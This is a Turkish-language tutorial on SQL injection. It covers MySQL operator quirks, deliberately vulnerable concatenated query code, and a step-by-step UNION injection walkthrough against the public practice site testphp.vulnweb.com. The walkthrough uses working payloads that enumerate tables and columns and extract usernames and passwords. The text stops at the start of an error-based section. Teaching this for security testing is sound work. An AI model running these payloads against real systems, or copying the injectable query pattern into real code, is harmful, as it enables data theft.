# SQL Injection zafiyetinin tanımı
Saldırganların yazdığınız web yazılımını kullanarak veritabanında kendi SQL sorgularını çalıştırabilme işidir. 

# SQL'i anlamak
```sql
SELECT 1; 

/* 
+---+
| 1 |  id
+---+
| 1 | kolon
+---+
 */

SELECT 2-1;

/* 
+-----+
| 2-1 |  
+-----+
|  1  | 
+-----+
 */

SELECT 2+1;

/* 
+-----+
| 2+1 |  
+-----+
|  3  | 
+-----+
 */

SELECT '2-1';

/* 
+-----+
| 2-1 |  
+-----+
| 2-1 | 
+-----+
 */

SELECT '2'-'1'; 

/* 
+---------+
| '2'-'1' |  
+---------+
|    1    | 
+---------+
stringi int'e cast ediyor
 */

SELECT '2'+'1';  

/* 
+---------+
| '2'+'1' |  
+---------+
|    3    | 
+---------+
string concatenation değil yine inte cast ediyor
 */

SELECT '2'+'a'; 
/* 
+---------+
| '2'+'a' |  
+---------+
|    2    | 
+---------+
string'i int'e cast etti ama a'yı inte çeviremediği için 0 aldı
 */

SELECT 'b'+'a';

/*
+---------+
| 'b'+'a' |  
+---------+
|    0    | 
+---------+
 */

SELECT '2' '1';

/*
+---------+
|    2    |  
+---------+
|    21   | 
+---------+
boslugu string concatenation olarak algılıyor.
 */

SELECT concat('2','1');

/*
+---------------------+
|  concat('2','1')    |  
+---------------------+
|         21          | 
+---------------------+
yukarıdaki sorgu ile tamamen aynı sonuç döner
 */

SELECT '2' '1' 'a';

/*
+---------+
|    2    |  
+---------+
|   21a   | 
+---------+
 */

SELECT '2' '1' 'a'-1;

/*
+---------------------+
|    '2' '1' 'a'-1    |  
+---------------------+
|        20           | 
+---------------------+
 */

SELECT 2^1;

/*
+-------+
|  2^1  |  
+-------+
|   3   | 
+-------+
 */

SELECT 2^2;

/*
+-------+
|  2^2  |  
+-------+
|   0   | 
+-------+

^, XOR operandı
 */

SELECT !1;

/*
+-------+
|  !1   |  
+-------+
|   0   | 
+-------+
 */

SELECT ~1;

/*
+--------------------------+
|           ~1             |  
+--------------------------+
|   18446744073709551614   | 
+--------------------------+
max integer input
 */

```

Farklı veritabanı yönetim dillerinde bu operandlar da farklı sonuçlar doğurur. 

```sql
create database test; //test veritabanı oluşturduk. 

use test;

CREATE TABLE users ( //internetten tablo bulup oluşturduk
id INT(6) UNSIGNED AUTO_INCREMENT PRIMARY KEY,
firstname VARCHAR(30) NOT NULL,
lastname VARCHAR(30) NOT NULL
);

INSERT INTO users (firstname, lastname) VALUEs ('mehmet','ince'); //mehmet ince kullanıcısını ekledik

select * from users; //users tablosundaki her şeyi getir.
/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+

*/ 

INSERT INTO users (firstname, lastname) VALUEs ('mehmet ','ince'); //mehmet isminin sonuna bir boşluk koyduk
INSERT INTO users (firstname, lastname) VALUEs ('mehmet  ','ince'); // bir bışluk daha koyduk

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+
| 2  | mehmet     |   ince   |
+----+------------+----------+
| 3  | mehmet     |   ince   |
+----+------------+----------+
| 4  | mehmet     |   ince   |
+----+------------+----------+

*/ 

select * from users WHERE firstname = 'mehmet';

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+
| 2  | mehmet     |   ince   |
+----+------------+----------+
| 3  | mehmet     |   ince   |
+----+------------+----------+
| 4  | mehmet     |   ince   |
+----+------------+----------+
sonuna space eklememize rağmen hepsini getiriyor.

SELECT'te veritabanı varsayılan olarak döndüğü verinin üzerinde 
boşluğu gözardı etmezken burada gözardı ediyor. 
*/ 

```

Bu durum siber güvenlikte önemlidir çünkü ‘mehmet’ adına sahip bir yönetici olduğu senaryoyu düşünelim. Biz gidip ‘mehmet ‘ ismini oluşturarak sisteme kaydımızı yapalım. Parolamı unuttum dediğinde sistem bizi ismimize (firstname) göre işlem yaparsa bu durum manipüle edilebilir çünkü INSERT’te ‘mehmet’ ile ‘mehmet ‘ isimlerinin aynı şekilde ele alındığını gördük. 

Bu bizim websitemizin adresi:
> `www.x.com/?id=1`

Websiteye giden istek sonucu tetiklenen backend yapısı:
```python

id = request.get('id') #kullanıcıdan id parametresini aldık

query = "SELECT * FROM haberler WHERE id ="+id

result = db.execute(query)

if result.size() > 0: #demek ki veritabanından bir veri döndü
	for i in result: #result'ın her birinde dön
		print(i.title) #her dönen verinin title'ını (başlığını) döndür
else:
	print("haber yok") #veritabanından veri dönmüyorsa da "haber yok" yazdır.

```

> Penetration testinde (Sızma testinde) kod kısmını görmeyiz, göreceğimiz şey internet sitesinden dönen cevaptır (response).


***

`www.x.com/?id=1`  şeklinde siteye gittiğimizde arkada çalışan sorgu:
```sql
SELECT * FROM haberler WHERE id = 1;
```

Bu sorgu çalışır, bir önceki users tablomuzda deneyecek olursak da:
```sql
SELECT * FROM users WHERE id = 1;

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+

*/
```

`www.x.com/?id=1` sitesine yaptığımız sorgunun response’unun basitçe şöyle olduğunu düşünelim.
```html
<html>
MDISEC
</html>
```

sonrasında `www.x.com/?id=2` sitesine gidelim. Bu sefer arkada çalışan sorgu:
```sql
SELECT * FROM haberler WHERE id = 2;
```
ve response:
```html
<html>
LUNIZZ
</html>
```

Şimdi de `www.x.com/?id=2-1` yazalım
```sql
SELECT * FROM haberler WHERE id = 2-1; 
//bu sorgunun 1 sonucunu getirdigini SQL'i anlamak kısmında ogrendik
```
response olarak yine aşağıdaki gözükecek.
```html
<html>
MDISEC
</html>
```

Genel güvenlik zafiyetleri için 2 tane hikaye vardır.

1. Zafiyetin tespiti
2. Zafiyetin sömürülmesi

Tespit, elinde kaynak kod olsa onu okuyarak tespit edilebilir fakat hacker’ın elinde kod olmadığı için sistemin çalışma şeklini anlayarak zafiyetin tespitini yapmalı. 

Sorguların 1 ve 2 olarak yapılması geliştirici için beklenen bir davranıştır (expected behaviour) fakat 1 için yapılacak sorguyu 2-1 şeklinde yazmak beklenmeyen ve standart olmayan bir davranıştır ve bu yolla zafiyetin tespiti yapılabilir.

SQL Injection bulurken her zaman kendinize bir referans noktası seçilir, bizim bu örneğimizde ise referans noktamız hemen aşağıdadır, bu beklenen davranıştır (expected behaviour):

```
www.x.com/?id=1

SELECT * FROM haberler WHERE id = 1;

<html>
MDISEC
</html>
```

Sen veritabanına bir işlem yaptırtıp yine aynı referans noktana dönebiliyorsan ******************************************************planladığın işlem veritabanında çalıştı demektir.****************************************************** Yani sen çalışan sorgunun sonuna ne yazarsan yaz çalışacak demektir.
```
www.x.com/?id=1

SELECT * FROM haberler WHERE id = 1asdasdasd;

<html>
MDISEC
</html>
```

Veritabanına direkt erişimin var gibi ama senden önce yazılanlardan kurtulamıyorsun. Her SQLi vakasında limitasyonları anlamak gerekmektedir. sondaki 1 değiştirilebilir fakat önceki kısımlar sizin elinizde değildir geliştiricinin varsayılan olarak ayarladığı kısımlardır. Burada yapılması gereken kendi sorgunu buna ekleyebilmektir.

Veritabanında peşpeşe sorgu yazmaya imkan sağlayan bir operand vardır: UNION
# SQL Injection Tipleri
## UNION SQL Injection

```sql
SELECT * FROM haberler WHERE id = 1
UNION //uniondan sonra kendi istediğimiz sorguyu yazabiliriz.
SELECT * FROM //peki buradan nereye devam edeceğiz? 
```
Union’ın bir limitasyonu vardır. Kolon sayılarının aynı olması gerekmektedir.

Pratik yapmak üzere bu işler için tasarlanıp yayınlanmış olan bir siteye gideceğiz : [http://testphp.vulnweb.com/](http://testphp.vulnweb.com/)

> http://testphp.vulnweb.com/listproducts.php?cat=1


Güvenlikçi buraya baktığında şunu görür : endpoint’in adı ************listproduct************ ise veritabanındaki **********products**********lar ile ilgili bir tabloya SELECT sorgusu çalışacak ve sonuç bize nizami bir şekilde gösterilecek. SELECT sorgusunun yapısını bilmesek bile kategori kolonunda ***cat*** kısmının bir id olduğunu görebiliriz.
yukarıdaki aramada gördüğümüz sonuç ile 

> http://testphp.vulnweb.com/listproducts.php?cat=2-1


arasındaki sonucu gözümüz ile karşılaştıralım.
Baktığımızda herhangi bir farklılık yok. Bu da demek oluyor ki veritabanında bizim örneğimizdeki gibi
```sql
SELECT * FROM haberler WHERE id = 1 UNION SELECT 
```
benzeri bir sorgu çalışıyor ve osnuna istediğimizi yazabiliriz. 

UNION’ın bir limitasyonunun olduğundan bahsetmiştik bu da sağdaki SELECT sorgusu ile soldaki SELECT sorgusunun kolon sayılarının aynı olması gerektiğiydi. Bu örnekte kaç kolon olduğunu bilmiyoruz bu yüzden gidip 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1


şeklinde yazacağız. Fakat karşımıza bir hata geldi.

### SQLI 1 FOTOĞRAFI

Hataya baktığımızda kolon sayılarımızın aynı olmadığını söylüyor. Bu hata bize verilmemiş de olabilirdi öyle bir durumda ise kontrol edilecek şey referans noktamıza dönüp dönmediğimizdir. 

Hatanın çıkmadığı senaryoda muhtemel backend kodu şu şekilde olabilir:

```python
id = request.get('id') #kullanıcıdan id parametresini aldık

query = "SELECT * FROM haberler WHERE id ="+id

try
	result = db.execute(query)
except Exception as e:
	pass

if result.size() > 0:
	for i in result:
		print(i.title)
else
	print("haber yok")

```

Fakat biz uygulamada hata aldık. Yapmamız gereken şey referans noktamıza gelene kadar artırma yapmak 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11

her artırmada hata alırken 11 yazdığımızda referans noktamıza geri döndük.

> Fakat bunu yapmadan önce kesinlikle 2-1 veya başka bir yöntemle sqli zafiyetinin olduğu tespit edilmelidir ancak sonrasında böyle bir denemeye girilmeli. Çünkü eğer bir zafiyet yoksa bu denemeler çok büyük bir zaman kaybı olur.

Referans sorgumuz ve yukarıdaki UNION eklenmiş sorgumuzun sonuçlarına baktığımızda sitenin en altında bir fark olduğunu görüyoruz.

# SQLI2 REFERANS VE UNION FOTOGRAFI

Bu 7,2,9 nedir?
```sql
SELECT * FROM haberler WHERE id = 1
UNION SELECT 1,2,3,4,5,6,7,8,9,10,11 
```
Bizden önce yazılı olan select sorgusunun 2,7 ve 9. kolonlarında dönen indisleri uygulama kodda yazdığımız **************print(i.title)************** gibi ekrana yaz demektir. Yani biz bunlardan birinde helper bir fonksiyon çağırırsak veritabanından veri çekmiş oluruz. 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11


arkada çalışan sorgu
```sql
SELECT * FROM haberler WHERE id = 1
UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11 
```
#SQLI3 VERSION FOTOĞRAFI

Fakat ekrana gelen tek sonuç bu değil daha birçok işimizin olmadğı veri de ekrana geliyor. Bunların gelmesini engellemek için de ilk sorgunun cevap dönmemesini sağlamamız gerekiyor. Bunu yapmak için mevcut olmayan bir id yazacağız böylelikle veritabanından sonuç ***empty result*** dönecektir ve bizim karşımıza istediğimiz 2. sorgu haricinde bilgi gelmeyecektir.

```sql
SELECT * FROM haberler WHERE id = -9999999
UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11 
```
> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11

# SQLI4 FOTOĞRAFLARI 
Farklı helper fonksiyonlarını yazarak deneyelim. version() yerine database() yazalım ve veritabanının adına bakalım.

> [testphp.vulnweb.com/listproducts.php?cat=-9999999](http://testphp.vulnweb.com/listproducts.php?cat=-9999999) UNION SELECT 1,2,3,4,5,6,database(),8,9,10,11

# SQLI 5 FOTOĞRAFI

sorgumuzun sonuna FROM yazıp geliştirip, genişleteceğiz fakat hangi tablo adından hangi verileri çekeceğiz? tablo adı nedir? Nasıl bulacağız? 

# SQLI 6 WORKBENCH
MySQL workbench görüldüğü gibi tablo isimlerini biliyor fakat nasıl? Bu mantık bizim de nasıl öğreneceğimizi gösterecek.

İlişkisel her veritabanı sisteminde o sistemdeki tablo, kolon isimlerini barındıran bir sistem bilgi tablosu vardır. mysql için de sorgu:

```sql
SELECT COLUMN_NAME FROM information_schema.columns WHERE table_schema='[database]' AND  table_name='[table_name]' AND COLUMN_NAME LIKE '[wildcard]'
```

mysql workbench de aynısını yapıyor. 

Tablo isimlerini alalım 

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,table_name,8,9,10,11 FROM information_schema.tables WHERE table_schema = database()

# SQLI 7 TABLO ISIMLERI

*****users***** tablosundan isimleri çekmek istiyorsan da

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,column_name,8,9,10,11 FROM information_schema.columns WHERE table_name= ‘users’


# sqli_8_users_tablosu

kullanıcı isimlerine (username) erişelim

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,uname,8,9,10,11 FROM users

# sqli_9_uname
kullanıcı adı = test

parolaya erişelim

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,pass,8,9,10,11 FROM users

# sqli_10_pass

parola = test

> [testphp.vulnweb.com/listproducts.php?cat=-9999999](http://testphp.vulnweb.com/listproducts.php?cat=-9999999) UNION SELECT 1,2,3,4,5,6,concat(uname,':MDISEC:',pass),8,9,10,11 FROM users


regex mantığı ile username, password ikilisini aynı anda ayırarak yazdırdık. Birbirinden ayırmak için de MDISEC ifadesini kullandık.

# sqli_11_regex
Daha düzgün bir regex de aşağıdaki şekilde daha programlamatik olarak yazılabilir.

> (.*)::MDISEC::(.*)


MySQL için information_theme kullanıyoruz fakat diğer farklı veritabanları için farklı sorgular gerektmektedir bunları da internetten arayarak bulabiliriz.


***

## Error Based SQL Injection
try-exception olmadığında nasıl olacak?

```python
id = request.get('id')

query = "SELECT * FROM haberler WHERE id="+id

if result.size() > 0:
	for i in result:
		print(i.title)
else:
	print("haber yok")
```

Syntax hatası olduğunda karşımızda direkt olarak bir hata dönüyorsa buradan veri çekmek için güzel bir yol vardır.



